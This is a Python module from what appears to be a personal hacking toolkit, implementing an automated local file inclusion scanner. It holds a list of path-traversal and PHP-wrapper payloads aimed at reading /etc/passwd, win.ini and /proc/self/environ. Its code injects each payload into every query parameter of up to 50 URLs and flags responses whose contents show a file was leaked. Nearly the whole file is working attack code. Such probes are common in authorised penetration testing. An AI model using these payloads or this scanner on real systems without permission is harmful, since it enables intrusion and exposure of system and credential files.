# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_lfi.py — REPLACE. Auto-expands targets from findings.
import urllib.parse
import re
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_lfi",
    "category": "web",
    "description": "LFI probe — traversal, wrappers, auto-expands from findings",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {"TARGET": None, "DELAY": "0.3", "EXPAND": "yes"}
REQUIRED = ["TARGET"]

PAYLOADS = [
    "../../../../etc/passwd", "../../../../../../../../etc/passwd",
    "....//....//....//etc/passwd", "..%2F..%2F..%2F..%2Fetc%2Fpasswd",
    "..\\..\\..\\..\\windows\\win.ini", "/etc/passwd",
    "php://filter/convert.base64-encode/resource=/etc/passwd",
    "php://filter/convert.base64-encode/resource=index",
    "file:///etc/passwd", "/proc/self/environ",
]
MARKERS = ["root:x:0:0", "daemon:x:", "[extensions]", "PATH=", "cm9vdDp4OjA6MA"]


def _marker(body):
    for m in MARKERS:
        if m in (body or ""):
            return m
    return None


def _test_url(client, url, findings):
    hits = 0
    parsed = urllib.parse.urlparse(url)
    if not parsed.query:
        return 0
    params = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
    base_url = urllib.parse.urlunparse(parsed._replace(query=""))
    for field in params:
        for payload in PAYLOADS:
            q = {k: (v[0] if v else "") for k, v in params.items()}
            q[field] = payload
            r = client.get(base_url + "?" + urllib.parse.urlencode(q))
            if not r.ok:
                continue
            m = _marker(r.body)
            if m:
                found(f"LFI: param '{field}' payload {payload!r} @ {url}")
                if findings:
                    findings.add_vuln({
                        "type": "lfi_confirmed",
                        "url": url,
                        "param": field,
                        "detail": f"payload {payload!r} marker {m}",
                    }, severity="HIGH")
                hits += 1
                break
    return hits


def run(options, findings=None):
    given = options["TARGET"].strip()
    expand = options.get("EXPAND", "yes").lower() == "yes"
    client = get_client(findings.workspace if findings else "default")
    module("LFI PROBE")
    info(f"Input target: {given}")

    if expand and findings:
        targets = [u for u in findings.expand_targets(given, mode="urls") if "?" in u]
        if not targets:
            targets = [given]
        info(f"findings expansion: {len(targets)} param-bearing URL(s)")
    else:
        targets = [given]

    divider()
    total = 0
    for i, url in enumerate(targets[:50], 1):
        info(f"[{i}/{min(len(targets), 50)}] {url}")
        try:
            total += _test_url(client, url, findings)
        except KeyboardInterrupt:
            break
        except Exception as e:
            warn(f"  error: {e}")

    divider()
    if total:
        success(f"LFI probe complete — {total} finding(s)")
    else:
        info(f"LFI probe complete — no LFI in {min(len(targets), 50)} target(s)")